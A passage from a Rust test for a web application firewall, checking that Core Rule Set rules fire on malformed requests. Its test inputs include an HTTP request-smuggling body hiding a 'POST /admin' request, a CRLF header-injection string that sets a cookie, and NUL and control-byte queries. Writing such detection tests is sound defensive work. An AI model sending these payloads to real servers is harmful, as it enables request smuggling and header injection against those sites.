    //    - 920170: GET/HEAD with non-zero Content-Length body smuggling indicator (PL2, Error=4)
    //    - 920270: Raw CR/LF/control bytes in headers or URI (PL3, Warning=3)
    let crs_strict = CrsRuleSet::compile(&WafRuleset::CrsStrict, &[], &[])?;

    // GET request carrying a non-zero Content-Length AND missing Host header (smuggling probe)
    let smuggling_get = RequestInspectionInput {
        method: "GET",
        uri: "/index.html",
        host: None,
        content_length: Some(64),
        body: Some(b"POST /admin HTTP/1.1\r\nHost: internal\r\n\r\n"),
        ..RequestInspectionInput::default()
    };
    let eval_smug = crs_strict.evaluate(&smuggling_get, 5);
    assert!(eval_smug.threshold_exceeded);
    assert!(eval_smug.matches.iter().any(|m| m.rule_id == 920_170));
    assert!(eval_smug.matches.iter().any(|m| m.rule_id == 920_280));

    // Embedded NUL byte in query triggers 920100 immediately (Critical = 5)
    let nul_req = RequestInspectionInput {
        method: "GET",
        uri: "/search",
        query: Some("q=hello%00world"),
        host: Some("example.com"),
        ..RequestInspectionInput::default()
    };
    let eval_nul = crs_strict.evaluate(&nul_req, 5);
    assert!(eval_nul.threshold_exceeded);
    assert!(eval_nul.matches.iter().any(|m| m.rule_id == 920_100));

    // Bare CRLF in request-line URI/query is rejected by `pingora_http::RequestHeader::build`.
    assert!(
        RequestHeader::build("GET", b"/redirect?next=/home\r\nSet-Cookie: evil=1", None).is_err()
    );

    // Disallowed ASCII control bytes (`0x0b`, `0x7f`) in query string trigger CRS 920270 (PL3+).
    let ctrl_query_req = RequestInspectionInput {
        method: "GET",
        uri: "/redirect",
        query: Some("next=/home\x0b\x7f"),
        host: Some("example.com"),
        ..RequestInspectionInput::default()
    };
    let eval_ctrl = crs_strict.evaluate(&ctrl_query_req, 3);
    assert!(eval_ctrl.threshold_exceeded);
    assert!(eval_ctrl.matches.iter().any(|m| m.rule_id == 920_270));

    Ok(())
}
